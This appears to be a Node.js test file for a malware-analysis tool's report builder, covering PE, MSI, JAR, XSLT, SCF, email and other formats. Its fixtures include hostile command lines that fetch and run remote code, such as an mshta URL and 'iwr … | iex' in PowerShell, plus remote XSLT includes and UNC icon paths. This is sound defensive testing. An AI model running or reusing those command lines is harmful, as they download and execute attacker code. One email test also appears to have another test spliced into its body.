'use strict';
// report-facts.test.js — the format facts a report node carries
// (src/report-facts.js), on hand-made parse data and on the real
// analysers of the text formats.
//
// A producer reads only `findings` and the format id, so these run in
// Node without a DOM: the same code runs when the contents scan captures a
// member and, later, outside the page. What they pin: each format's facts
// say what the Summary used to say about it, from structured data the
// analyser left (never from the text of a detection row), with Loupe's
// own field names, and reference tables marked as detail.

const test = require('node:test');
const assert = require('node:assert/strict');
const { loadModules, host } = require('../helpers/load-bundle.js');

const ctx = loadModules([
  'src/constants.js', 'src/renderer-helpers.js', 'src/hashes.js', 'src/mitre.js', 'src/binary-class.js',
  'src/verdict.js', 'src/file-format.js', 'src/inner-files.js', 'src/binary-summary.js', 'src/binary-verdict.js',
  'src/binary-anomalies.js', 'src/report-schema.js', 'src/report-facts.js', 'src/report-model.js',
  'src/renderers/mof-renderer.js', 'src/renderers/xslt-renderer.js', 'src/renderers/scf-renderer.js',
  'src/renderers/library-ms-renderer.js', 'src/renderers/wasm-renderer.js',
], {
  expose: ['ReportFacts', 'LoupeReport', 'LoupeReportSchema', 'IOC', 'MofRenderer', 'XsltRenderer',
    'ScfRenderer', 'LibraryMsRenderer', 'WasmRenderer'],
});
const { ReportFacts, LoupeReport, LoupeReportSchema, IOC } = ctx;

const enc = (s) => new TextEncoder().encode(s).buffer;
const groups = (f, id) => {
  const out = ReportFacts.collect(f, { format: { id: id || null }, size: 1000 });
  return Object.assign(Object.fromEntries(out.groups.map(g => [g.key, g])), { _out: out });
};
const pairs = (g) => Object.fromEntries(g.pairs);
const build = (f, id, extra) => LoupeReport.build(Object.assign({
  findings: f, name: 'sample', size: 1000, format: { id, tag: id },
}, extra || {}));

test('every producer runs on empty findings without facts', () => {
  const out = ReportFacts.collect({}, {});
  assert.deepEqual(host(out.groups), []);
  assert.deepEqual(host(out.scripts), []);
  assert.deepEqual(host(out.bodies), []);
  assert.ok(ReportFacts.PRODUCERS.length >= 20);
});

test('a producer that throws loses only its own facts', () => {
  const f = { peInfo: { get coff() { throw new Error('boom'); } }, msiCustomActions: [{ action: 'A', type: '0x0022', severity: 'critical' }] };
  const g = groups(f);
  assert.ok(g['error.pe'], 'the failure is a fact of its own');
  assert.ok(g['msi.customActions'], 'other producers still ran');
});

test('PE: headers, identifiers, imports by suspicion, reference tables as detail', () => {
  const pe = {
    coff: { machineStr: 'AMD64 (x64)', numSections: 2, timestampStr: '2010-11-20 09:46:13 UTC', characteristicsFlags: ['EXECUTABLE_IMAGE'] },
    optional: { magicStr: 'PE32+', entryPoint: 0x90b4, imageBase: 0x400000, subsystemStr: 'Windows GUI', dllCharFlags: ['NX_COMPAT'] },
    security: { aslr: true, dep: true, cfg: false, signed: false },
    versionInfo: { CompanyName: 'Contoso', OriginalFilename: 'evil.exe' },
    debugInfo: { pdbPath: 'C:\\build\\evil.pdb', guid: 'ABC', age: 2 },
    imphash: 'd'.repeat(32),
    imports: [
      { dllName: 'KERNEL32.dll', functions: [{ name: 'VirtualAlloc', isSuspicious: true }, { name: 'Sleep' }] },
      { dllName: 'msvcrt.dll', functions: [{ name: 'memcpy' }] },
    ],
    sections: [{ name: '.text', virtualSize: 0x100, rawDataSize: 0x200, entropy: 6.4321, charFlags: ['CODE'] }],
    certificates: [{ subjectStr: 'CN=Contoso', issuerStr: 'CN=CA', serialNumber: '01', publicKeyAlgorithm: 'RSA', publicKeySize: 2048 }],
    isAutoHotkey: true, autoHotkeyOffset: 0x1000, autoHotkeyScript: 'Run, calc.exe\r\nExitApp',
  };
  const f = { peInfo: pe, riskReasons: [{ label: 'No Authenticode signature', severity: 'medium' }],
    autoExec: ['No Authenticode signature', 'Packed with UPX'], externalRefs: [], metadata: { Linker: '9.0' } };
  const g = groups(f, 'pe');
  assert.equal(pairs(g['pe.headers']).Machine, 'AMD64 (x64)');
  assert.equal(pairs(g['pe.headers'])['Entry point'], '0x90b4');
  assert.equal(pairs(g['pe.security']).CFG, false);
  assert.equal(pairs(g['pe.ids'])['PDB path'], 'C:\\build\\evil.pdb');
  assert.equal(g['pe.version'].keys, 'file', 'version-info names come from the file');
  assert.deepEqual(host(g['pe.imports.suspicious'].rows), [['KERNEL32.dll', 1, 2, 'VirtualAlloc']]);
  assert.equal(g['pe.imports.suspicious'].detail, false);
  assert.equal(g['pe.imports'].detail, true);
  assert.equal(g['pe.sections'].detail, true);
  assert.deepEqual(host(g['pe.sections'].rows[0]), ['.text', '0x100', '0x200', 6.43, 'CODE']);
  assert.equal(g['pe.certificates'].rows[0][0], 'CN=Contoso');
  assert.equal(g['binary.triage'].kind, 'fields', 'triage from BinaryVerdict over the parse data');
  // Said once: a scored reason is not repeated as a security issue.
  assert.deepEqual(host(g.issues.items), ['Packed with UPX']);
  // The compiled AutoHotkey script is a script the file carries.
  assert.equal(g._out.scripts.length, 1);
  assert.equal(g._out.scripts[0].text, 'Run, calc.exe\nExitApp');
  assert.equal(g._out.metadataDetail, true);
  // In the report: a script node with the source as its body.
  const r = build(f, 'pe');
  const s = r.root.children.find(c => c.kind === 'script');
  assert.equal(s.label, 'AutoHotkey script');
  assert.equal(r.bodies[s.bodies[0].id], 'Run, calc.exe\nExitApp');
  assert.equal(r.root.facts.find(x => x.key === 'metadata').detail, true);
  assert.deepEqual(host(LoupeReportSchema.validate(r)), []);
});

test('ELF and Mach-O: headers, libraries, suspicious symbols, entitlements as a body', () => {
  const elf = {
    ident: { classStr: 'ELF64', dataStr: 'little' }, header: { typeStr: 'EXEC', machineStr: 'x86-64', entry: 0x401000 },
    interpreter: '/lib64/ld-linux-x86-64.so.2', security: { nx: true, pie: false, relro: 'partial' },
    neededLibs: ['libc.so.6'], dynsyms: [{ name: 'ptrace', _suspicious: true, type: 'FUNC', bind: 'GLOBAL' }, { name: 'puts' }],
    sections: [{ name: '.text', typeStr: 'PROGBITS', size: 16 }],
  };
  const e = groups({ elfInfo: elf });
  assert.equal(pairs(e['elf.header']).Interpreter, '/lib64/ld-linux-x86-64.so.2');
  assert.equal(pairs(e['elf.security']).RELRO, 'partial');
  assert.deepEqual(host(e['elf.needed'].items), ['libc.so.6']);
  assert.deepEqual(host(e['elf.symbols.suspicious'].rows), [['ptrace', 'FUNC', 'GLOBAL']]);
  assert.deepEqual(host(e['elf.symbols'].items), ['puts']);
  assert.equal(e['elf.sections'].detail, true);

  const mo = {
    cputypeStr: 'ARM64', filetypeStr: 'MH_EXECUTE', ncmds: 20, uuid: 'U', security: { pie: true, codeSign: true },
    codeSignature: { identifier: 'com.example.app', teamID: 'TEAM1', flags: 0x10000 },
    dylibs: [{ name: '/usr/lib/libSystem.B.dylib', currentVersion: '1.0' }],
    symbols: [{ name: '_ptrace', category: 'suspicious' }],
    entitlements: '<plist><key>com.apple.security.get-task-allow</key></plist>',
  };
  const m = groups({ machoInfo: mo });
  assert.equal(pairs(m['macho.signature'])['Team ID'], 'TEAM1');
  assert.equal(pairs(m['macho.signature']).Flags, '0x10000');
  assert.deepEqual(host(m['macho.symbols.suspicious'].items), ['_ptrace']);
  assert.equal(m._out.bodies[0].key, 'entitlements');
  const r = build({ machoInfo: mo }, 'macho');
  assert.ok(r.bodies['/#entitlements'].includes('get-task-allow'));
});

test('MSI: custom actions from the analyser\'s rows; an inline script becomes a node', () => {
  const f = {
    msiCustomActions: [
      { action: 'RunIt', type: '0x0022', kind: 'EXE with command-line (existing file)', source: 'SystemFolder', target: 'cmd /c calc', severity: 'critical', script: null },
      { action: 'Js', type: '0x0025', kind: 'JScript from property', source: null, target: 'var s = new ActiveXObject("WScript.Shell");', severity: 'critical', script: 'JScript' },
    ],
    externalRefs: [], metadata: { customActionCount: 2 },
  };
  const g = groups(f, 'msi');
  assert.deepEqual(host(g['msi.customActions'].columns), ['Action', 'Type', 'Kind', 'Source', 'Target', 'Runs', 'Flags', 'Severity']);
  assert.equal(g['msi.customActions'].rows[0][4], 'cmd /c calc');
  const r = build(f, 'msi');
  const s = r.root.children.find(c => c.kind === 'script');
  assert.equal(s.name, 'Js');
  assert.equal(s.bodies[0].lang, 'javascript');
});

test('MSI: a command line longer than a report value is a text node whole, the Target\'s own included', () => {
  const MSI = loadModules(['src/constants.js', 'src/inner-files.js', 'src/renderers/ole-cfb-parser.js', 'src/renderers/msi-renderer.js'], { expose: ['MsiRenderer'] });
  const line = 'mshta http://evil.example.invalid/a.hta ' + 'A'.repeat(9000);
  const a = new MSI.MsiRenderer()._assessCustomAction({ Action: 'Long', Type: 0x22, Source: 'TempFolder', Target: line },
    { props: new Map(), binaries: new Map(), rows: [], helperCache: new Map() });
  const f = { msiCustomActions: [a.fact], externalRefs: [], metadata: { customActionCount: 1 } };
  const r = build(f, 'msi');
  const s = r.root.children.find(c => c.kind === 'script' && c.name === 'Long');
  assert.ok(s, 'a text node');
  assert.equal(r.bodies[s.bodies[0].id], line);
});

test('X.509, JAR, ClickOnce, MSIX and browser extensions', () => {
  const x = groups({ x509Certs: [{ subjectStr: 'CN=a', issuerStr: 'CN=b', version: 3, serialNumber: '01',
    extensions: [{ name: 'Subject Alternative Name', value: 'DNS:a.example', critical: false }] }], summary: '1 certificate' });
  assert.equal(pairs(x['x509.cert1']).Version, 'v3');
  assert.equal(x['x509.cert1.extensions'].rows[0][2], 'DNS:a.example');

  const j = groups({ jarInfo: { mainClass: 'a.Main', manifest: { attrs: { 'Main-Class': 'a.Main' } },
    behaviour: [{ id: 'reverse-shell', severity: 'critical', label: 'Reverse shell', unit: 'a.Main', evidence: ['java/net/Socket.<init>', 'cmd.exe'] }],
    capabilities: [{ id: 'exec', name: 'process execution', classes: 2 }],
    classes: ['a/Main.class'], classesRead: 1, classesTotal: 3, obfuscation: ['short names'] } });
  assert.equal(pairs(j.jar)['Main-Class'], 'a.Main');
  assert.equal(pairs(j.jar)['Classes analysed'], '1 of 3');
  assert.equal(j['jar.manifest'].keys, 'file');
  assert.deepEqual(host(j['jar.behaviour'].rows), [['Reverse shell', 'critical', 'a.Main', 'java/net/Socket.<init> · cmd.exe']]);
  assert.deepEqual(host(j['jar.capabilities'].rows), [['process execution', 2]]);

  const c = groups({ clickOnceInfo: { kind: 'deployment', deployment: { codebase: 'http://x.example/app.application', install: true },
    trust: { fullTrust: true }, signature: { hasSignature: false } } });
  assert.equal(pairs(c.clickonce)['Codebase over plain HTTP'], true);
  assert.match(pairs(c.clickonce)['Requested trust'], /FullTrust/);
  assert.equal(pairs(c.clickonce).Signature, 'unsigned');

  const m = groups({ msixInfo: { containerKind: 'package', identity: { name: 'App', publisher: 'CN=x' }, hasSignature: false,
    capabilities: [{ name: 'runFullTrust', restricted: true }],
    applications: [{ id: 'A', executable: 'a.exe', extensions: [{ category: 'windows.startupTask', executable: 'a.exe', enabled: true, severity: 'high' }] }] } });
  assert.equal(pairs(m.msix).Signature, 'unsigned (sideload only)');
  assert.deepEqual(host(m['msix.capabilities'].rows), [['runFullTrust', 'restricted']]);
  assert.equal(m['msix.extensions'].rows[0][1], 'windows.startupTask');

  const b = groups({ browserExtInfo: { containerKind: 'xpi', name: 'Ext', permissions: ['tabs'], hostPermissions: ['<all_urls>'],
    contentScripts: [{ matches: ['<all_urls>'], js: ['c.js'], runAt: 'document_start' }], updateUrl: 'http://upd.example/u.json' } });
  assert.equal(pairs(b.browserext)['Mozilla signature'], 'unsigned');
  assert.equal(pairs(b.browserext)['Update channel'], 'plain HTTP');
  assert.deepEqual(host(b['browserext.permissions'].rows[1]), ['<all_urls>', 'host', 'every site']);
  assert.equal(b['browserext.content'].rows[0][1], 'c.js');
});

test('MOF, XSLT, SCF and library-ms: the analysers record structured data', () => {
  const mofText = [
    'instance of __EventFilter as $F { Query = "SELECT * FROM __InstanceModificationEvent WITHIN 60"; };',
    'instance of CommandLineEventConsumer {};',
    'instance of __FilterToConsumerBinding {};',
    'instance of __FilterToConsumerBinding {};',
  ].join('\n');
  const mf = new ctx.MofRenderer().analyzeForSecurity(enc(mofText), 'x.mof');
  const mg = groups(mf, 'mof');
  assert.equal(pairs(mg.mof)['__FilterToConsumerBinding entries'], 2);
  assert.deepEqual(host(mg['mof.classes'].rows[0]), ['__FilterToConsumerBinding', 2]);
  assert.deepEqual(host(mg['mof.wql'].items), ['SELECT * FROM __InstanceModificationEvent WITHIN 60']);

  const xs = new ctx.XsltRenderer().analyzeForSecurity(enc([
    '<xsl:stylesheet>', '<msxsl:script language="JScript">x</msxsl:script>',
    '<xsl:include href="https://evil.example/load.xsl"/>', '</xsl:stylesheet>',
  ].join('\n')), 'x.xsl');
  const xg = groups(xs, 'xslt');
  assert.equal(pairs(xg.xslt)['msxsl:script blocks with a language'], 1);
  assert.deepEqual(host(xg['xslt.remote'].rows), [['<xsl:include href>', 'https://evil.example/load.xsl']]);

  const sc = new ctx.ScfRenderer().analyzeForSecurity(enc('[Shell]\nCommand=2\nIconFile=\\\\evil.example\\s\\i.ico\n'), 'x.scf');
  const sg = groups(sc, 'scf');
  assert.equal(pairs(sg['scf.Shell']).IconFile, '\\\\evil.example\\s\\i.ico');
  assert.equal(sg['scf.Shell'].keys, 'mixed', 'the section name in the title is the file\'s');

  const lm = new ctx.LibraryMsRenderer().analyzeForSecurity(enc(
    '<libraryDescription><simpleLocation><url>\\\\evil.example\\share</url></simpleLocation></libraryDescription>'), 'x.library-ms');
  const lg = groups(lm, 'libraryms');
  assert.deepEqual(host(lg['libraryms.locations'].rows), [['url', 'unc', '\\\\evil.example\\share']]);
});

test('WASM and PCAP: module tables with suspicious imports marked; capture lists', () => {
  const w = groups({ wasmInfo: { version: 1, modulehash: 'a'.repeat(64), sections: [{ id: 1, size: 12, offset: 8 }],
    imports: [{ module: 'env', field: 'proc_exit', kindName: 'function', suspicious: 'high' }, { module: 'env', field: 'memory', kindName: 'memory' }],
    exports: [{ name: '_start', kindName: 'function', index: 7 }], types: [], memory: { initial: 17, maximum: null } } });
  assert.equal(pairs(w.wasm)['Memory (maximum pages)'], 'unbounded');
  assert.deepEqual(host(w['wasm.imports.suspicious'].rows), [['env', 'proc_exit', 'function', 'high']]);
  assert.equal(w['wasm.sections'].rows[0][1], 'type');

  const p = groups({ pcapInfo: { formatLabel: 'libpcap (LE)', linktype: 1, linktypeName: 'ETHERNET', packetCount: 6,
    dnsNames: ['evil.example'], httpHosts: ['plain.example'], httpBasicAuthCount: 1, tlsSnis: ['tls.example'],
    ipCounts: new Map([['1.1.1.1', 2], ['8.8.8.8', 3]]), telnetSeen: true } });
  assert.equal(pairs(p.pcap)['Link type'], '1 (ETHERNET)');
  assert.equal(pairs(p.pcap)['Plaintext protocols'], 'Telnet (TCP/23)');
  assert.deepEqual(host(p['pcap.talkers'].rows), [['8.8.8.8', 3], ['1.1.1.1', 2]]);
});

test('generic metadata names a format uses are relabelled by the detected format, not the name', () => {
  const f = { metadata: { title: 'VOL_1', creator: 'Acme', other: 'x' } };
  const g = groups(f, 'iso');
  assert.deepEqual(host(g.iso.pairs), [['Volume ID', 'VOL_1'], ['Publisher', 'Acme']]);
  const r = build(f, 'iso');
  const meta = r.root.facts.find(x => x.key === 'metadata');
  assert.deepEqual(host(meta.fields), [{ key: 'other', value: 'x' }], 'the relabelled keys are not repeated');
  assert.equal(groups(f, 'plaintext').iso, undefined);
});

test('MITRE: techniques named by capability rows, by tactic', () => {
  const f = { externalRefs: [
    { type: IOC.PATTERN, url: 'Process injection (CreateRemoteThread) [T1055.002]', severity: 'high' },
    { type: IOC.PATTERN, url: 'Inside: a.zip [T1055.002]', severity: 'critical', _inner: true },
  ] };
  const g = groups(f);
  assert.equal(g.mitre.rows.length, 1);
  assert.equal(g.mitre.rows[0][1], 'T1055.002');
  assert.equal(g.mitre.rows[0][3], 'high', 'the mirror rows of members are not this file\'s');
});

test('email: the decoded message is a body; HTML forms and HTA blocks are tables', () => {
  const r = build({ reportBodies: [{ key: 'body', label: 'Message text', lang: 'text', text: 'Pay now' }],
    htmlForms: [{ action: 'https://x.example/login', method: 'POST', hasPassword: true }],
    htaScripts: [{ language: 'VBScript', lines: 3, chars: 40 }] }, 'eml', { text: 'From: a\r\n\r\nPay now' });

test('email: recorded bodies can stand in for the file\'s raw text', () => {
  const f = { reportFileText: false, reportBodies: [
    { key: 'headers', label: 'Message headers', lang: 'text', text: 'From: a' },
    { key: 'body', label: 'Message text', lang: 'text', text: 'Pay now' }] };
  const r = build(f, 'eml', { text: 'From: a\r\n\r\nPay now\r\nUEsDBBQAAAAI' });
  assert.deepEqual(host(r.root.bodies.map(b => b.key)), ['headers', 'body'], 'no raw MIME body');
  assert.equal(r.bodies['/#text'], undefined);
  assert.deepEqual(host(LoupeReportSchema.validate(r)), []);
});
  assert.deepEqual(host(r.root.bodies.map(b => b.key)), ['body', 'text'], 'the decoded text before the raw file');
  assert.equal(r.bodies['/#body'], 'Pay now');
  const g = Object.fromEntries(r.root.facts.map(x => [x.key, x]));
  assert.deepEqual(host(g['html.forms'].rows), [['https://x.example/login', 'POST', true]]);
  assert.deepEqual(host(g['hta.scripts'].rows), [['VBScript', 3, 40]]);
  assert.deepEqual(host(LoupeReportSchema.validate(r)), []);
});

test('MSI: a command line longer than a report value is a text of its own', () => {
  const long = 'powershell -c "iwr https://x.invalid/a | iex" ' + 'A'.repeat(5000);
  const f = { msiCustomActions: [{ action: 'Big', type: '0x0c01', kind: 'DLL', source: 'WixCA', target: 'WixQuietExec64', runs: long, severity: 'critical' }], externalRefs: [], metadata: {} };
  const r = build(f, 'msi');
  const s = r.root.children.find(c => c.kind === 'script' && c.name === 'Big');
  assert.ok(s, 'a node for it');
  assert.equal(r.bodies[s.bodies[0].id], long);
});
